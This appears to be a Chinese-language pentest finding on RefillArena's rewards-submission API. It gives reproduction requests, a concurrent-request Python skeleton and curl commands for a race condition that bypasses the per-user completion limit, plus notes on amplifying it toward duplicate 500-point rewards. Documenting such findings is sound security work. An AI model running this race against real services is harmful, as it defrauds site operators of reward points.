# RefillArena /api/rewards/tasks/submit 「先查后写」竞态 → maxCompletionsPerUser=1 被并发穿透

## 指纹
- Next.js + NextAuth + MongoDB 的积分/任务型商城。
- `GET /api/rewards/tasks` 回 `tasks[].maxCompletionsPerUser` / `pointsReward` / `canSubmit` / `pending`。
- 提交为 `multipart/form-data`；会话 cookie 为 `__Secure-next-auth.session-token`。

## 前置
1. 一个已登录普通账号（该站注册闸门缺失，可匿名自建，见 kb#835）。
2. 任意 ≥600x400 的 PNG 截图（1x1 会报 `Image is too small or corrupted`）。
3. 目标任务 `maxCompletionsPerUser=1` 且当前无 pending 提交。

## 四步复现

### 0) 读任务表，锁定 taskId 与上限
```http
GET /api/rewards/tasks HTTP/1.1
Host: <target>
Cookie: __Secure-next-auth.session-token=<session>
```
→ 200：
```json
{"tasks":[{"_id":"<taskId>","pointsReward":100,"maxCompletionsPerUser":1,
           "canSubmit":true,"requiresScreenshot":true,"cooldownDays":0}],
 "points":{"total":0,"available":0,"lifetime":0}}
```
（同站其它任务供放大参考：Tiktok/Instagram/Facebook 各 100 分 max=1，Trustpilot 500 分 max=2。）

### 1) 串行基线
```
POST /api/rewards/tasks/submit
Cookie: 同上
Content-Type: multipart/form-data
body: taskId=<taskId> + screenshot=<600x400 PNG>
```
→ 201：
```json
{"message":"Submission received and is pending review.",
 "submission":{"_id":"...","status":"pending","pointsReward":100}}
```

### 2) 串行上限自证（必做，否则分不清是竞态还是设计允许）
立刻再串行提交同一 taskId → **409**
```json
{"error":"You already have a pending submission for this reward."}
```
串行连打 5 次全部 409 ⇒ 上限校验确实存在。

### 3) 并发穿透
同一 Cookie、同一 taskId、每请求独立 multipart（同一张 PNG），**用 `threading.Barrier` 让 10 线程同刻起跑**：
```python
import threading, urllib.request
barrier = threading.Barrier(10)
def fire():
    barrier.wait()
    # 独立构造 multipart body + 同一 Cookie 发 POST
```
实测分布：`Counter({201: 3, 'TLS UNEXPECTED_EOF': 7})`
- 3 个 `201 {"message":"Submission received and is pending review."}`
- 7 个连接被重置（`SSL: UNEXPECTED_EOF_WHILE_READING`）——边缘对高并发直接断连，属正常噪声。

### 4) 落库确认
```http
GET /api/rewards/tasks/my-submissions HTTP/1.1
Cookie: 同上
```
→ 200 / 950B，3 条同 taskId 的 pending 记录：
```json
{"_id":"6af22b24fcf52419ff67e64e","taskId":"<taskId>","status":"pending","pointsReward":100,"createdAt":"...20:20:52.527Z"}
{"_id":"6af22b24fcf52419ff67e64c", ... ,"createdAt":"...20:20:52.525Z"}
{"_id":"6af22b24fcf52419ff67e64a", ... ,"createdAt":"...20:20:52.518Z"}
```
再 `GET /api/rewards/tasks` → 该任务 `canSubmit=false, max=1, pending=3, approved=0`。

## 判据
- **串行 409 vs 并发 3×201 且 my-submissions 实读 3 条同 taskId** ⇒ 校验是「先查后写」，非原子，竞态成立。
- 影响上限自检：`GET /api/user/points` 仍 `{"available":0,"lifetime":0,"redeemed":0}`，pending 不即时发分 ⇒ 本条限于「完成次数配额重复占用」，severity=medium；若管理端审核不做 taskId 去重，可放大为多份奖励。

## 失败常见原因
- 用串行或低并发打，永远只看到 409（必须同刻起跑：Barrier / 连接池预热）。
- 截图尺寸不达标 → 400 `Image is too small or corrupted`。
- 用 JSON 而非 multipart → 直接 400。
- 把 7 个 TLS 断连当成失败：目标边缘对高并发断连，重试/降并发即可。

## 放大面（下一步）
- 对 `maxCompletionsPerUser=2` 的 500 分任务做同法压测，确认通过条数是否随窗口放大；
- 观察审批侧是否也按 taskId 去重（若不去重，配额重复 = 奖励重复）。

---

# 补注（finding 1486，2026-11-10）：这里的 409 不是「到上限」，而是「存在任一 pending 即拒」

## 现象（同一端点，另一层语义）
任务 `6a9407ac9f7e0e1c5ab6a0ff`（Trustpilot，pointsReward=500）：

| 步骤 | 请求 | 实测 |
|---|---|---|
| 1 | `GET /api/rewards/tasks` | 200，`maxCompletionsPerUser=2, myPendingCount=1, myApprovedCount=0, canSubmit=true, cooldownUntil=null` —— 服务端自述**还可提交 1 次** |
| 2 | `POST /api/rewards/tasks/submit`（multipart：`taskId` + `note` + `screenshot=600x400 真 PNG`） | **HTTP 409**，`len=66`，`{"error":"You already have a pending submission for this reward."}` |
| 3 | `GET /api/rewards/tasks/my-submissions` | 200 / 1136B，该 taskId **仅 1 条** pending（2026-11-09T20:28:20.192Z），其余 5 条为 Facebook×3 / Instagram / Tiktok |

⇒ 第 3 步排除「已达 max=2」的解释，409 的真实判据是**「该 taskId 已有任意 pending 就拒」**。

## 复现命令（三步，缺一不可）
```bash
T=https://<target>; TID=<24位 taskId>; JAR=jar.txt   # 需 --noproxy '*' / requests trust_env=False
# A) 服务端自述状态（阳性基线：canSubmit 必须为 true 且 pending < max，否则本条不成立）
curl -sS --noproxy '*' -b $JAR "$T/api/rewards/tasks" \
  | jq --arg t "$TID" '.tasks[]|select(._id==$t)|{maxCompletionsPerUser,myPendingCount,myApprovedCount,canSubmit,cooldownUntil}'
# B) 实际提交：期望 200/201，实测 409
curl -sS --noproxy '*' -b $JAR -o resp.txt -w '%{http_code} %{size_download}\n' \
  -F "taskId=$TID" -F "note=baseline upload probe" \
  -F "screenshot=@base600.png;type=image/png" \
  "$T/api/rewards/tasks/submit"; cat resp.txt
# C) 数 pending 条数（区分「存在即拒」还是「到上限」）
curl -sS --noproxy '*' -b $JAR "$T/api/rewards/tasks/my-submissions" \
  | jq --arg t "$TID" '[.submissions[]|select(.taskId==$t)]|length'
```
**判据三件套**：`canSubmit=true` ∧ `myPendingCount < maxCompletionsPerUser` ∧ 提交仍 409 ∧ `my-submissions` 里该 taskId 的 pending 数 == myPendingCount ⇒ 「存在 pending 即拒」成立，读面/写面矛盾。

## 该怎么用（以及为什么定 low）
- **不是取分原语**：不产生积分、不返回他人数据、不泄露密钥、无权限提升。危害仅在状态机/客户端契约不一致——客户端 UI 会按 `canSubmit=true` 引导用户做一次必然失败的提交。
- **对利用面是收窄**：上文的并发 TOCTOU 只在「该 taskId 尚无 pending」的窗口内有效；一旦落了一条 pending（如 Facebook 的 3 条），再打该 taskId 一律 409，没有二次窗口。
- **上传面测试提醒**：`requiresScreenshot=true` 的任务在已有 pending 的账号上永远拿不到 200/201，因此**没法规观察 screenshot 的落点/存储位置**。要测上传写入面，必须换一个 `myPendingCount=0` 的干净账号，或换一个从未提交过的 taskId。

## 失败常见原因 / 假阴性陷阱
- **看到 409 就断言「到上限」**：本站 max=2 且 pending=1 时同样 409。必须用 `my-submissions` 数条数来区分，否则会把本条 bug 误记成正常配额。
- 用 `GET /api/rewards/tasks` 的 `canSubmit` 当权威判据：它只反映计数逻辑，写面用的是另一套前置门。
- **未覆盖对照**：用 `myPendingCount=0` 的干净账号对同一 taskId 提交是否返回 200/201，本轮未执行（若仍 409，则说明该 409 与 pending 无关，须另找原因）。